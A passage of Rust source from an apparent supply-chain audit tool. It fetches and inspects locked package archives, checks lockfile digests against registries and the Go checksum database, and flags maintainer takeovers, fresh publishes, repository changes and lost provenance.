            ChecksumKind::Sha512Sri => {
                let d = self
                    .sha512_b64
                    .get_or_insert_with(|| b64.encode(sha2::Sha512::digest(bytes)));
                ck.value.strip_prefix("sha512-") == Some(d.as_str())
            }
            _ => false,
        }
    }
}

/// Archives fetched for one package version.
#[derive(Default)]
struct FetchedArchives {
    /// `(label, content digest, locked artifacts covered)` of every fetched artifact, in
    /// target order. Artifacts with identical bytes keep their own labels so they are still
    /// compared per artifact.
    parts: Vec<(String, [u8; 32], usize)>,
    /// Archive bytes by content digest (each distinct archive stored once).
    blobs: HashMap<[u8; 32], Vec<u8>>,
    /// Locked artifacts that could not be inspected (over a download/read limit, beyond the
    /// artifact cap, unmatched to registry files, not fetchable from the registry, or missing
    /// from an evidence bundle that holds other archives of the package version).
    gaps: Vec<String>,
    /// All locked artifacts of the package version.
    total: usize,
    /// The evidence bundle holds no archive at all for this package version.
    no_bundle_archives: bool,
}

/// Fetch the locked archives of `node`. Coverage gaps are returned in
/// [`FetchedArchives::gaps`] when the provider inspects archives. An evidence bundle may
/// supply metadata without any archive for a package version (a warning, counted in the
/// report's archive coverage); once it supplies at least one archive of that version, every
/// other locked artifact it lacks is a coverage gap.
fn fetch_locked_archives(
    provider: &dyn EvidenceProvider,
    req: &EvidenceRequest,
    node: &PackageNode,
    meta: Option<&RegistryPackageMeta>,
    warnings: &mut Vec<String>,
) -> FetchedArchives {
    let mut fetched = FetchedArchives::default();
    let active = provider.fetches_archives();
    let bundle = provider.mode() == TransparencyMode::Bundle;
    let pkg = format!("{}@{}", node.key.name, node.key.version);
    let provider_artifacts = provider.artifact_archives(req);
    let plan = archive_targets(node, meta, &provider_artifacts);
    fetched.total = plan.total;
    // Planning-limit gaps: the tool did not consider or fetch these artifacts, whatever the
    // evidence source holds, so they are always kept.
    let mut cap_gaps: Vec<String> = Vec::new();
    if plan.overflow > 0 {
        cap_gaps.push(format!(
            "{} locked artifacts beyond the {MAX_ARCHIVE_CANDIDATES}-artifact planning limit were not considered",
            plan.overflow
        ));
    }
    if !plan.skipped.is_empty() {
        cap_gaps.push(format!(
            "{} locked artifacts beyond the {MAX_ARCHIVES_PER_PACKAGE}-artifact inspection limit were not inspected: {}",
            plan.skipped.len(),
            list_artifacts(&plan.skipped)
        ));
    }
    if !plan.unmatched.is_empty() {
        let msg = format!(
            "{} locked artifact{} not among the registry's release files: {}",
            plan.unmatched.len(),
            if plan.unmatched.len() == 1 {
                " is"
            } else {
                "s are"
            },
            list_artifacts(&plan.unmatched)
        );
        if active {
            fetched.gaps.push(msg);
        } else if plan.targets.is_empty() {
            warnings.push(format!("archive not inspected for {pkg}: {msg}"));
        }
    }
    // Coverage messages that depend on what was fetched.
    let mut coverage: Vec<String> = Vec::new();
    // Live registries must serve every official archive; bundles may be partial.
    let must_fetch =
        active && provider.mode() == TransparencyMode::Online && req.origin.is_official();
    // Whether the bundle inventory holds any archive of this package version (package-level
    // or artifact-specific), independent of which archives the plan requests.
    let holds_archives = bundle && provider.holds_archives(req);
    let mut missing: Vec<String> = Vec::new();
    let fetch_one = |artifact: Option<&str>,
                     url: Option<&str>,
                     label: &str,
                     fetched: &mut FetchedArchives,
                     warnings: &mut Vec<String>|
     -> Fetch {
        let target = ArchiveTarget { artifact, url };
        match provider.fetch_archive(req, &target) {
            Ok(Some(bytes)) => Fetch::Got(bytes),
            Ok(None) if must_fetch => {
                fetched
                    .gaps
                    .push(format!("{label}: not available from the registry"));
                Fetch::Failed
            }
            Ok(None) => Fetch::Missing,
            Err(EvidenceError::LimitExceeded(m)) => {
                fetched.gaps.push(format!("{label}: {m}"));
                Fetch::Failed
            }
            Err(EvidenceError::Unavailable(m)) if must_fetch || bundle => {
                fetched.gaps.push(format!("{label}: {m}"));
                Fetch::Failed
            }
            Err(EvidenceError::Unavailable(m)) => {
                warnings.push(format!("archive fetch degraded for {pkg}: {m}"));
                Fetch::Failed
            }
        }
    };
    let store = |fetched: &mut FetchedArchives, label: String, bytes: Vec<u8>, covers: usize| {
        let digest: [u8; 32] = Sha256::digest(&bytes).into();
        fetched.blobs.entry(digest).or_insert(bytes);
        fetched.parts.push((label, digest, covers));
    };
    for t in &plan.targets {
        match fetch_one(
            Some(&t.artifact),
            t.url.as_deref(),
            &t.artifact,
            &mut fetched,
            warnings,
        ) {
            Fetch::Got(bytes) => store(&mut fetched, t.artifact.clone(), bytes, t.covers),
            Fetch::Missing => missing.push(t.artifact.clone()),
            Fetch::Failed => {}
        }
    }
    if !plan.default_for.is_empty() {
        let label = match plan.default_for.as_slice() {
            [only] => only.clone(),
            _ => IMPLICIT_ARTIFACT.to_string(),
        };
        let several = plan.default_for.len() > 1;
        match fetch_one(
            None,
            plan.default_url.as_deref(),
            &label,
            &mut fetched,
            warnings,
        ) {
            Fetch::Got(bytes) if !several => {
                // The package-level archive covers the one remaining locked artifact only if
                // it is that artifact: with other locked artifacts it may be one of theirs.
                let only = &plan.default_for[0];
                let verified = plan.total <= 1
                    || node
                        .checksums
                        .get(only)
                        .is_some_and(|ck| ArchiveDigests::new(&bytes).matches(ck));
                if verified {
                    store(&mut fetched, label, bytes, 1);
                } else {
                    coverage.push(format!(
                        "1 locked artifact without an artifact-specific archive (the package-level archive does not match its locked digest): {only}"
                    ));
                    store(&mut fetched, IMPLICIT_ARTIFACT.to_string(), bytes, 0);
                }
            }
            Fetch::Got(bytes) => {
                // Several locked artifacts lack a specific archive: the package-level archive
                // is the one whose locked digest it matches; the others were not inspected.
                let mut digests = ArchiveDigests::new(&bytes);
                let owner = plan
                    .default_for
                    .iter()
                    .find(|k| {
                        count_plan_ops(1);
                        node.checksums.get(*k).is_some_and(|ck| digests.matches(ck))
                    })
                    .cloned();
                let rest: Vec<String> = plan
                    .default_for
                    .iter()
                    .filter(|k| Some(*k) != owner.as_ref())
                    .cloned()
                    .collect();
                coverage.push(format!(
                    "{} locked artifact{} without an artifact-specific archive (the package-level archive is {}): {}",
                    rest.len(),
                    if rest.len() == 1 { "" } else { "s" },
                    owner.as_deref().unwrap_or("none of the locked artifacts"),
                    list_artifacts(&rest)
                ));
                match owner {
                    Some(k) => store(&mut fetched, k, bytes, 1),
                    None => store(&mut fetched, label, bytes, 0),
                }
            }
            Fetch::Missing => missing.extend(plan.default_for.iter().cloned()),
            Fetch::Failed if several => coverage.push(format!(
                "{} locked artifacts without an artifact-specific archive were not inspected: {}",
                plan.default_for.len(),
                list_artifacts(&plan.default_for)
            )),
            Fetch::Failed => {}
        }
    }
    if bundle && !holds_archives {
        // Metadata-only bundle entry (or no entry): an explicitly supported mode. Not a
        // finding, but stated in the warnings and in the report's archive coverage. Planning
        // limit gaps are kept: they do not depend on the bundle's contents.
        fetched.gaps.extend(cap_gaps);
        if plan.total > 0 {
            fetched.no_bundle_archives = true;
            warnings.push(format!(
                "archive not inspected for {pkg}: the evidence bundle has no archive for this package version ({} locked artifact{})",
                plan.total,
                if plan.total == 1 { "" } else { "s" }
            ));
        }
        return fetched;
    }
    coverage.splice(0..0, cap_gaps);
    if bundle && !missing.is_empty() {
        coverage.push(format!(
            "{} locked artifact{} not in the evidence bundle: {}",
            missing.len(),
            if missing.len() == 1 { " is" } else { "s are" },
            list_artifacts(&missing)
        ));
    }
    if active {
        fetched.gaps.extend(coverage);
    } else {
        for msg in coverage {
            warnings.push(format!("{pkg}: {msg}"));
        }
    }
    fetched
}

/// Outcome of fetching one archive.
enum Fetch {
    Got(Vec<u8>),
    /// The evidence source has no such archive (not an error).
    Missing,
    /// Not fetched; the reason is already recorded as a gap or warning.
    Failed,
}

/// LRD-004 for a package that moved off its official registry while keeping a name/version
/// the official registry also publishes: the locked digests are compared with that official
/// release (the release the lockfile previously pointed at).
fn check_resourced_against_official(
    node: &PackageNode,
    official: &RegistryPackageMeta,
    intro_path: &[String],
    lf: &Option<String>,
    findings: &mut Vec<Finding>,
) {
    for (ak, locked_ck) in &node.checksums {
        if let Some(expected) = official.checksums.get(ak) {
            if !digests_equal(locked_ck.kind, &locked_ck.value, expected) {
                findings.push(make_finding(
                    RuleId::Lrd004,
                    Severity::Critical,
                    50,
                    node,
                    format!(
                        "Re-sourced {}@{} does not match the official registry release it replaced ({ak})",
                        node.key.name, node.key.version
                    ),
                    vec![
                        format!("locked source: {}", node.source.describe()),
                        format!("lockfile digest: {}", locked_ck.value),
                        format!("official registry digest: {expected}"),
                    ],
                    intro_path,
                    lf,
                ));
            }
        }
    }
}

/// Like [`evaluate_provider_rules`], additionally recording per-package transparency
/// verification outcomes (Go SumDB signature / inclusion status) into `transparency`.
pub fn evaluate_provider_rules_detailed(
    diff: &GraphDiff,
    provider: &dyn EvidenceProvider,
    opts: &AuditOptions,
    warnings: &mut Vec<String>,
    transparency: &mut TransparencyReport,
) -> Vec<Finding> {
    let mut coverage = ArchiveCoverage::default();
    evaluate_provider_rules_with_coverage(
        diff,
        provider,
        opts,
        warnings,
        transparency,
        &mut coverage,
    )
}

/// Like [`evaluate_provider_rules_detailed`], additionally counting how many locked artifacts
/// of the inspected packages had their archive inspected (when the provider supplies archives).
///
/// Evidence is requested per origin: official-registry metadata and archives are only used for
/// packages locked from the official registry; other origins only use evidence supplied for
/// that origin (e.g. an origin-qualified bundle entry).
pub fn evaluate_provider_rules_with_coverage(
    diff: &GraphDiff,
    provider: &dyn EvidenceProvider,
    opts: &AuditOptions,
    warnings: &mut Vec<String>,
    transparency: &mut TransparencyReport,
    coverage: &mut ArchiveCoverage,
) -> Vec<Finding> {
    if provider.mode() == TransparencyMode::Offline {
        return Vec::new();
    }

    let mut findings = Vec::new();
    let lf = Some(opts.lockfile_path.clone());

    let mut inspect_target = |old_node: Option<&PackageNode>,
                              new_node: &PackageNode,
                              intro_path: &[String]| {
        let eco = new_node.key.ecosystem;
        let Some(new_req) = evidence_request(new_node) else {
            return;
        };
        let new_meta = match provider.fetch_metadata(&new_req) {
            Ok(m) => m,
            Err(e) => {
                warnings.push(format!(
                    "metadata lookup degraded for {}@{}: {e}",
                    new_node.key.name, new_node.key.version
                ));
                None
            }
        };
        if new_meta.is_none() && !new_req.origin.is_official() {
            warnings.push(format!(
                    "no registry evidence for {}@{} from {}; official-registry evidence is not applied to other origins",
                    new_node.key.name,
                    new_node.key.version,
                    new_node.source.describe()
                ));
        }

        let old_req = old_node.and_then(evidence_request);
        let old_meta = match (old_node, &old_req) {
            (Some(on), Some(req)) => match provider.fetch_metadata(req) {
                Ok(m) => m,
                Err(e) => {
                    warnings.push(format!(
                        "base metadata lookup degraded for {}@{}: {e}",
                        on.key.name, on.key.version
                    ));
                    None
                }
            },
            _ => None,
        };
        // Ownership/provenance history is only comparable within one origin.
        let same_origin = old_req.as_ref().is_some_and(|r| r.origin == new_req.origin);
        let comparable_old_meta = if same_origin { old_meta.as_ref() } else { None };

        // Moved off the official registry: compare with the official release of the same
        // name/version, which is what the lockfile pointed at before.
        if old_req.as_ref().is_some_and(|r| r.origin.is_official()) && !new_req.origin.is_official()
        {
            let official_req =
                EvidenceRequest::official(eco, &new_node.key.name, &new_node.key.version);
            if let Ok(Some(off)) = provider.fetch_metadata(&official_req) {
                check_resourced_against_official(new_node, &off, intro_path, &lf, &mut findings);
            }
        }

        if let Some(ref nm) = new_meta {
            check_registry_integrity(new_node, nm, intro_path, &lf, &mut findings);
            if eco == Ecosystem::GoSum {
                if let Some(check) =
                    check_go_sumdb(new_node, nm, intro_path, &lf, opts, &mut findings, warnings)
                {
                    transparency.go_sumdb.push(check);
                }
            }
            check_publish_freshness(new_node, nm, intro_path, &lf, opts, &mut findings);
            check_maintainer_shift(
                comparable_old_meta,
                new_node,
                nm,
                intro_path,
                &lf,
                &mut findings,
            );
            check_yanked_and_provenance(
                comparable_old_meta,
                new_node,
                nm,
                intro_path,
                &lf,
                &mut findings,
            );
        }

        // Only registry-provided archive URLs are ever fetched; lockfile-provided tarball or
        // wheel URLs are attacker-controlled and must never trigger outbound requests.
        let head = fetch_locked_archives(provider, &new_req, new_node, new_meta.as_ref(), warnings);
        // Everything that kept this version's archives from being fully inspected, reported
        // as one Medium finding per package.
        let mut gaps = head.gaps.clone();
        let several = head.parts.len() > 1;
        // Locked artifacts whose archive was inspected (an unsafe archive counts: it was
        // inspected and reported).
        let mut covered = 0usize;

        let mut head_parts: Vec<(String, ArchiveInspection)> = Vec::new();
        // Identical bytes under several artifact labels are inspected (and reported) once.
        let mut inspected: HashMap<[u8; 32], Option<ArchiveInspection>> = HashMap::new();
        let mut unsafe_digests: HashSet<[u8; 32]> = HashSet::new();
        for (label, digest, covers) in &head.parts {
            if let Some(prev) = inspected.get(digest) {
                if let Some(i) = prev {
                    covered += covers;
                    head_parts.push((label.clone(), i.clone()));
                } else if unsafe_digests.contains(digest) {
                    covered += covers;
                }
                continue;
            }
            let Some(head_bytes) = head.blobs.get(digest) else {
                continue;
            };
            if eco == Ecosystem::GoSum {
                if let Some(locked_zip) = new_node.checksums.get("go:zip") {
                    if let Ok(actual_h1) = compute_go_dirhash_h1(head_bytes) {
                        if actual_h1 != locked_zip.value {
                            findings.push(make_finding(
                                RuleId::Lrd004,
                                Severity::Critical,
                                50,
                                new_node,
                                format!(
                                    "Go module zip dirhash mismatch for {}@{}",
                                    new_node.key.name, new_node.key.version
                                ),
                                vec![
                                    format!("locked go.sum h1: {}", locked_zip.value),
                                    format!("computed archive h1: {actual_h1}"),
                                ],
                                intro_path,
                                &lf,
                            ));
                        }
                    }
                }
            }

            // High only for unsafe archives (path traversal, decompression bomb); an
            // archive that merely cannot be (fully) inspected is a Medium finding.
            match inspect_archive(eco, head_bytes) {
                Ok(i) => {
                    gaps.extend(i.incomplete.iter().map(|r| {
                        if several {
                            format!("{label}: {r}")
                        } else {
                            r.clone()
                        }
                    }));
                    inspected.insert(*digest, Some(i.clone()));
                    covered += covers;
                    head_parts.push((label.clone(), i));
                }
                Err(e) if matches!(e, crate::error::LrdError::ArchiveUnsafe(_)) => {
                    inspected.insert(*digest, None);
                    unsafe_digests.insert(*digest);
                    covered += covers;
                    findings.push(make_finding(
                        RuleId::Lrd003,
                        Severity::High,
                        35,
                        new_node,
                        format!(
                            "Archive safety violation while inspecting {}@{}: {e}",
                            new_node.key.name, new_node.key.version
                        ),
                        vec![e.to_string()],
                        intro_path,
                        &lf,
                    ));
                }
                Err(e) => {
                    inspected.insert(*digest, None);
                    findings.push(make_finding(
                        RuleId::Lrd003,
                        Severity::Medium,
                        15,
                        new_node,
                        format!(
                            "Archive for {}@{} is uninspectable: {e}",
                            new_node.key.name, new_node.key.version
                        ),
                        vec![e.to_string()],
                        intro_path,
                        &lf,
                    ));
                }
            }
        }

        if provider.fetches_archives() {
            let covered = covered.min(head.total);
            coverage.inspected = coverage.inspected.saturating_add(covered);
            coverage.not_inspected = coverage.not_inspected.saturating_add(head.total - covered);
            if head.no_bundle_archives {
                coverage.packages_without_archives =
                    coverage.packages_without_archives.saturating_add(1);
            }
        }
        if !gaps.is_empty() {
            findings.push(make_finding(
                RuleId::Lrd003,
                Severity::Medium,
                15,
                new_node,
                format!(
                    "Archive for {}@{} could not be fully inspected for install hooks",
                    new_node.key.name, new_node.key.version
                ),
                gaps,
                intro_path,
                &lf,
            ));
        }
        if head_parts.is_empty() {
            return;
        }
        let base_parts = match (old_node, &old_req) {
            (Some(on), Some(req)) => {
                let mut base_warnings = Vec::new();
                let base =
                    fetch_locked_archives(provider, req, on, old_meta.as_ref(), &mut base_warnings);
                let inspected: HashMap<[u8; 32], ArchiveInspection> = base
                    .blobs
                    .iter()
                    .filter_map(|(d, b)| inspect_archive(eco, b).ok().map(|i| (*d, i)))
                    .collect();
                let parts: Vec<(String, ArchiveInspection)> = base
                    .parts
                    .iter()
                    .filter_map(|(l, d, _)| inspected.get(d).map(|i| (l.clone(), i.clone())))
                    .collect();
                if parts.is_empty() {
                    None
                } else {
                    Some(parts)
                }
            }
            _ => None,
        };

        findings.extend(evaluate_artifact_hook_delta(
            new_node,
            base_parts.as_deref(),
            &head_parts,
            intro_path,
            opts,
        ));
    };

    for m in &diff.mutated_in_place {
        inspect_target(Some(&m.old_node), &m.new_node, &m.intro_path);
    }
    for a in &diff.added {
        inspect_target(None, &a.node, &a.intro_path);
    }
    for u in &diff.updated {
        let old_primary = u.old_nodes.first();
        for nn in &u.new_nodes {
            inspect_target(old_primary, nn, &u.intro_path);
        }
    }

    findings
}

/// Compare a locked digest with a registry digest. Hex digests are case-insensitive; base64
/// encodings (SRI, Go `h1:`) and opaque values are compared exactly.
pub fn digests_equal(kind: ChecksumKind, locked: &str, registry: &str) -> bool {
    match kind {
        ChecksumKind::Sha256Hex | ChecksumKind::Sha1Hex => locked.eq_ignore_ascii_case(registry),
        ChecksumKind::Sha512Sri
        | ChecksumKind::Sha256Sri
        | ChecksumKind::GoH1
        | ChecksumKind::Opaque => locked == registry,
    }
}

fn check_registry_integrity(
    node: &PackageNode,
    meta: &RegistryPackageMeta,
    intro_path: &[String],
    lf: &Option<String>,
    findings: &mut Vec<Finding>,
) {
    for (ak, locked_ck) in &node.checksums {
        if let Some(expected) = meta.checksums.get(ak) {
            if !digests_equal(locked_ck.kind, &locked_ck.value, expected) {
                findings.push(make_finding(
                    RuleId::Lrd004,
                    Severity::Critical,
                    50,
                    node,
                    format!(
                        "Registry checksum mismatch for {}@{} ({ak})",
                        node.key.name, node.key.version
                    ),
                    vec![
                        format!("lockfile digest: {}", locked_ck.value),
                        format!("registry digest: {expected}"),
                    ],
                    intro_path,
                    lf,
                ));
            }
        }
    }
}

/// Verify a Go module's locked `go:zip` / `go:mod` hashes against the Go checksum database proof
/// (signed tree head from a trusted verifier key, signed record, and RFC 6962 inclusion when
/// available). Returns the per-package outcome for the report's transparency section.
fn check_go_sumdb(
    node: &PackageNode,
    meta: &RegistryPackageMeta,
    intro_path: &[String],
    lf: &Option<String>,
    opts: &AuditOptions,
    findings: &mut Vec<Finding>,
    warnings: &mut Vec<String>,
) -> Option<GoSumdbCheck> {
    let zip = node.checksums.get("go:zip").map(|c| c.value.as_str());
    let modh = node.checksums.get("go:mod").map(|c| c.value.as_str());
    if zip.is_none() && modh.is_none() {
        return None;
    }
    let mut check = GoSumdbCheck {
        module: node.key.name.clone(),
        version: node.key.version.clone(),
        checked_artifacts: [("go:zip", zip), ("go:mod", modh)]
            .iter()
            .filter(|(_, v)| v.is_some())
            .map(|(k, _)| k.to_string())
            .collect(),
        ..GoSumdbCheck::default()
    };
    let Some(ref proof) = meta.go_sumdb_proof else {
        check.error = Some("no Go SumDB proof available from evidence provider".to_string());
        return Some(check);
    };
    match verify_go_sumdb_proof(
        proof,
        &node.key.name,
        &node.key.version,
        zip,
        modh,
        &opts.sumdb_keys,
    ) {
        Ok(v) => {
            check.verifier = Some(v.verifier_name);
            check.tree_size = Some(v.tree_size);
            check.note_signature_verified = v.note_signature_verified;
            check.inclusion_verified = v.inclusion_verified;
            if !v.inclusion_verified {
                warnings.push(format!(
                    "Go SumDB inclusion not verified for {}@{}: signed tree head and record checked, but no inclusion proof (tlog tiles) was available",
                    node.key.name, node.key.version
                ));
            }
        }
        Err(err) => {
            check.error = Some(err.to_string());
            findings.push(make_finding(
                RuleId::Lrd004,
                Severity::Critical,
                50,
                node,
                format!(
                    "Go SumDB transparency verification failed for {}@{}",
                    node.key.name, node.key.version
                ),
                vec![err.to_string()],
                intro_path,
                lf,
            ));
        }
    }
    Some(check)
}

fn check_publish_freshness(
    node: &PackageNode,
    meta: &RegistryPackageMeta,
    intro_path: &[String],
    lf: &Option<String>,
    opts: &AuditOptions,
    findings: &mut Vec<Finding>,
) {
    let Some(ref pub_str) = meta.published_at else {
        return;
    };
    let Ok(pub_ts) = parse_rfc3339_utc(pub_str) else {
        return;
    };
    let threshold_secs = (opts.freshness_days as i64).saturating_mul(86_400);
    let age_secs = opts.evaluated_at_unix - pub_ts;

    if age_secs < threshold_secs {
        let hours = (age_secs.max(0)) / 3600;
        let (severity, weight) = if age_secs < 86_400 {
            (Severity::High, 30)
        } else {
            (Severity::Medium, 20)
        };
        findings.push(make_finding(
            RuleId::Lrd005,
            severity,
            weight,
            node,
            format!(
                "Fresh publish ({hours}h old, <{}d threshold) for {}@{}",
                opts.freshness_days, node.key.name, node.key.version
            ),
            vec![
                format!("published_at: {pub_str}"),
                format!(
                    "evaluated_at: {}",
                    format_rfc3339_utc(opts.evaluated_at_unix)
                ),
                format!("age_hours: {hours}"),
            ],
            intro_path,
            lf,
        ));
    }
}

fn check_maintainer_shift(
    old_meta: Option<&RegistryPackageMeta>,
    node: &PackageNode,
    new_meta: &RegistryPackageMeta,
    intro_path: &[String],
    lf: &Option<String>,
    findings: &mut Vec<Finding>,
) {
    let Some(om) = old_meta else {
        return;
    };

    let norm_set = |v: &[String]| -> HashSet<String> {
        v.iter()
            .map(|s| s.trim().to_ascii_lowercase())
            .filter(|s| !s.is_empty())
            .collect()
    };
    let old_maint = norm_set(&om.maintainers);
    let new_maint = norm_set(&new_meta.maintainers);
    let norm_pub = |p: &Option<String>| {
        p.as_deref()
            .map(|s| s.trim().to_ascii_lowercase())
            .filter(|s| !s.is_empty())
    };
    let old_pub = norm_pub(&om.publisher);
    let new_pub = norm_pub(&new_meta.publisher);

    // Strong signals (High): full or strictly-majority maintainer takeover, unknown publisher,
    // repository owner change, HTTPS->HTTP/git:// repo transport downgrade, or unparseable new repo URL.
    let mut high_evidence = Vec::new();
    let mut high_weight: u8 = 0;
    // Medium signals: covert co-maintainer addition, 50% rotation with existing publisher, or
    // dropped repository URL metadata.
    let mut medium_evidence = Vec::new();
    // Weak signal (Low): only the publishing account differs and no maintainer data exists to
    // tell a co-owner release apart from a takeover (e.g. crates.io `published_by`).
    let mut low_evidence = Vec::new();

    if !old_maint.is_empty() && !new_maint.is_empty() {
        let removed_count = old_maint.difference(&new_maint).count();
        let added_count = new_maint.difference(&old_maint).count();
        if old_maint.is_disjoint(&new_maint) {
            high_evidence.push(format!(
                "maintainer set completely replaced: {:?} -> {:?}",
                om.maintainers, new_meta.maintainers
            ));
            high_weight = high_weight.max(30);
        } else if removed_count * 2 > old_maint.len() && added_count > 0 {
            high_evidence.push(format!(
                "majority maintainer takeover ({removed_count} of {} removed, {added_count} added): {:?} -> {:?}",
                old_maint.len(),
                om.maintainers,
                new_meta.maintainers
            ));
            high_weight = high_weight.max(30);
        } else if added_count > 0 {
            medium_evidence.push(format!(
                "maintainer set expanded/rotated ({removed_count} removed, {added_count} added): {:?} -> {:?}",
                om.maintainers, new_meta.maintainers
            ));
        }
    }

    if let Some(ref np) = new_pub {
        if old_pub.as_ref() != Some(np) {
            let shown = new_meta.publisher.as_deref().unwrap_or_default();
            if !old_maint.is_empty() {
                if !old_maint.contains(np) {
                    high_evidence.push(format!(
                        "new publisher '{shown}' was not in previous maintainer set"
                    ));
                    high_weight = high_weight.max(30);
                }
            } else if old_pub.is_some() {
                low_evidence.push(format!(
                    "publisher changed '{}' -> '{shown}' (no maintainer/owner data to compare)",
                    om.publisher.as_deref().unwrap_or_default()
                ));
            }
        }
    }

    match (&om.repository_url, &new_meta.repository_url) {
        (Some(old_repo), Some(new_repo)) => {
            if is_https_url(old_repo)
                && (is_insecure_http_url(new_repo) || is_plaintext_git_url(new_repo))
            {
                high_evidence.push(format!(
                    "source repository transport downgraded: '{old_repo}' -> '{new_repo}'"
                ));
                high_weight = high_weight.max(25);
            }
            match (extract_repo_owner(old_repo), extract_repo_owner(new_repo)) {
                (Some(o_owner), Some(n_owner)) => {
                    if o_owner != n_owner {
                        high_evidence.push(format!(
                            "source repository owner shifted: '{o_owner}' -> '{n_owner}'"
                        ));
                        high_weight = high_weight.max(30);
                    }
                }
                (Some(o_owner), None) => {
                    high_evidence.push(format!(
                        "source repository URL became unparseable (previously '{o_owner}'): '{new_repo}'"
                    ));
                    high_weight = high_weight.max(25);
                }
                _ => {}
            }
        }
        (Some(old_repo), None) => {
            medium_evidence.push(format!(
                "source repository metadata removed (previously '{old_repo}')"
            ));
        }
        _ => {}
    }

    let (severity, weight, evidence) = if !high_evidence.is_empty() {
        high_evidence.extend(medium_evidence);
        high_evidence.extend(low_evidence);
        (Severity::High, high_weight.max(25), high_evidence)
    } else if !medium_evidence.is_empty() {
        medium_evidence.extend(low_evidence);
        (Severity::Medium, 15, medium_evidence)
    } else if !low_evidence.is_empty() {
        (Severity::Low, 5, low_evidence)
    } else {
        return;
    };

    findings.push(make_finding(
        RuleId::Lrd006,
        severity,
        weight,
        node,
        format!(
            "Maintainer or ownership shift detected on {}@{}",
            node.key.name, node.key.version
        ),
        evidence,
        intro_path,
        lf,
    ));
}

fn check_yanked_and_provenance(
    old_meta: Option<&RegistryPackageMeta>,
    node: &PackageNode,
    new_meta: &RegistryPackageMeta,
    intro_path: &[String],
    lf: &Option<String>,
    findings: &mut Vec<Finding>,
) {
    let mut evidence = Vec::new();
    if new_meta.yanked {
        evidence.push("registry marks this version as yanked".to_string());
    }
    if let Some(ref dep) = new_meta.deprecated {
        evidence.push(format!("registry marks this version deprecated: {dep}"));
    }
    if let Some(om) = old_meta {
        if om.has_provenance && !new_meta.has_provenance {
            evidence.push(
                "provenance regression: previous version carried cryptographic attestation/provenance, new version dropped it".to_string(),
            );
        }
    }

    if !evidence.is_empty() {
        findings.push(make_finding(
            RuleId::Lrd007,
            Severity::High,
            25,
            node,
            format!(
                "Yanked, deprecated, or provenance-regressed release on {}@{}",
                node.key.name, node.key.version
            ),
            evidence,
            intro_path,
            lf,
        ));
    }
}

fn extract_repo_owner(url: &str) -> Option<String> {
    let trimmed = url.trim();
    if trimmed.is_empty() || trimmed.chars().any(|c| c.is_whitespace() || c.is_control()) {
        return None;
    }
    let clean = trimmed
        .strip_prefix("git+")
        .unwrap_or(trimmed)
        .trim_end_matches('/')
        .trim_end_matches(".git");

    // Standard scheme-based URLs: https://, http://, ssh://[user@], git://
    let after_scheme = clean
        .strip_prefix("https://")
        .or_else(|| clean.strip_prefix("HTTPS://"))
        .or_else(|| clean.strip_prefix("http://"))
        .or_else(|| clean.strip_prefix("HTTP://"))
        .or_else(|| clean.strip_prefix("ssh://"))
        .or_else(|| clean.strip_prefix("SSH://"))
        .or_else(|| clean.strip_prefix("git://"))
        .or_else(|| clean.strip_prefix("GIT://"));

    if let Some(rest) = after_scheme {
        let mut parts = rest.split('/');
        let raw_host = parts.next()?;
        let host = raw_host
            .rsplit_once('@')
            .map(|(_, h)| h)
            .unwrap_or(raw_host)
            .split(':')
            .next()
            .unwrap_or("")
            .to_ascii_lowercase();
        let owner = parts.next()?.to_ascii_lowercase();
        return if host.is_empty() || owner.is_empty() {
            None
        } else {
            Some(format!("{host}/{owner}"))
        };
    }

    // SCP-style git URLs: `git@host:owner/repo` (or `user@host:owner/repo`).
    if let Some((_, after_at)) = clean.split_once('@') {
        if let Some((raw_host, path)) = after_at.split_once(':') {
            let host = raw_host.to_ascii_lowercase();
            let owner = path
                .trim_start_matches('/')
                .split('/')
                .next()
                .unwrap_or("")
                .to_ascii_lowercase();
            if !host.is_empty()
                && !owner.is_empty()
                && host
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-'))
            {
                return Some(format!("{host}/{owner}"));
            }
        }
    }

    None
}

fn strip_registry_scheme_prefix(url: &str) -> &str {
    let trimmed = url.trim();
    trimmed
        .strip_prefix("sparse+")
        .or_else(|| trimmed.strip_prefix("registry+"))
        .or_else(|| trimmed.strip_prefix("git+"))
        .unwrap_or(trimmed)
}

fn is_insecure_http_url(url: &str) -> bool {
    let bare = strip_registry_scheme_prefix(url);
    bare.get(..7)
        .is_some_and(|p| p.eq_ignore_ascii_case("http://"))
}

fn is_https_url(url: &str) -> bool {
    let bare = strip_registry_scheme_prefix(url);
    bare.get(..8)
        .is_some_and(|p| p.eq_ignore_ascii_case("https://"))
}

fn is_plaintext_git_url(url: &str) -> bool {
    let bare = strip_registry_scheme_prefix(url);
    bare.get(..6)
        .is_some_and(|p| p.eq_ignore_ascii_case("git://"))
}

fn source_url(source: &PackageSource) -> Option<&str> {
    match source {
        PackageSource::OfficialRegistry { url }
        | PackageSource::CustomRegistry { url }
        | PackageSource::TarballUrl { url }
        | PackageSource::Git { url, .. } => Some(url.as_str()),
        PackageSource::Path { .. } | PackageSource::Workspace => None,
    }
}

fn is_official_host_url(url: &str) -> bool {
    let bare = strip_registry_scheme_prefix(url);
    crate::model::extract_url_host(bare)
        .as_deref()
        .is_some_and(|h| {
            matches!(
                h,
                "registry.npmjs.org"
                    | "registry.yarnpkg.com"
                    | "pypi.org"
                    | "files.pythonhosted.org"
                    | "pypi.python.org"
                    | "index.crates.io"
                    | "proxy.golang.org"
            )
        })
}

/// Host of an HTTPS registry URL, tolerating Cargo `registry+` / `sparse+` prefixes.
/// Rejects `http://`, userinfo (`@` in the authority), and ambiguous authorities while allowing
/// `@scope` in URL paths (such as scoped npm mirror tarballs).
fn https_registry_host(url: &str) -> Option<String> {
    let trimmed = url.trim();
    let bare = trimmed
        .strip_prefix("sparse+")
        .or_else(|| trimmed.strip_prefix("registry+"))
        .unwrap_or(trimmed);
    let (_, rest) = bare.split_once("://")?;
    let authority = rest.split(['/', '?', '#', '\\']).next().unwrap_or("");
    if bare.contains('\\') || authority.contains('@') {
        return None;
    }
    crate::model::extract_https_url_host(bare)
}

/// Host of any `http://` or `https://` registry URL for cross-host comparison.
fn any_registry_host(url: &str) -> Option<String> {
    let trimmed = url.trim();
    let bare = trimmed
        .strip_prefix("sparse+")
        .or_else(|| trimmed.strip_prefix("registry+"))
        .unwrap_or(trimmed);
    let (_, rest) = bare.split_once("://")?;
    let authority = rest.split(['/', '?', '#', '\\']).next().unwrap_or("");
    if bare.contains('\\') || authority.contains('@') {
        return None;
    }
    crate::model::extract_url_host(bare)
}

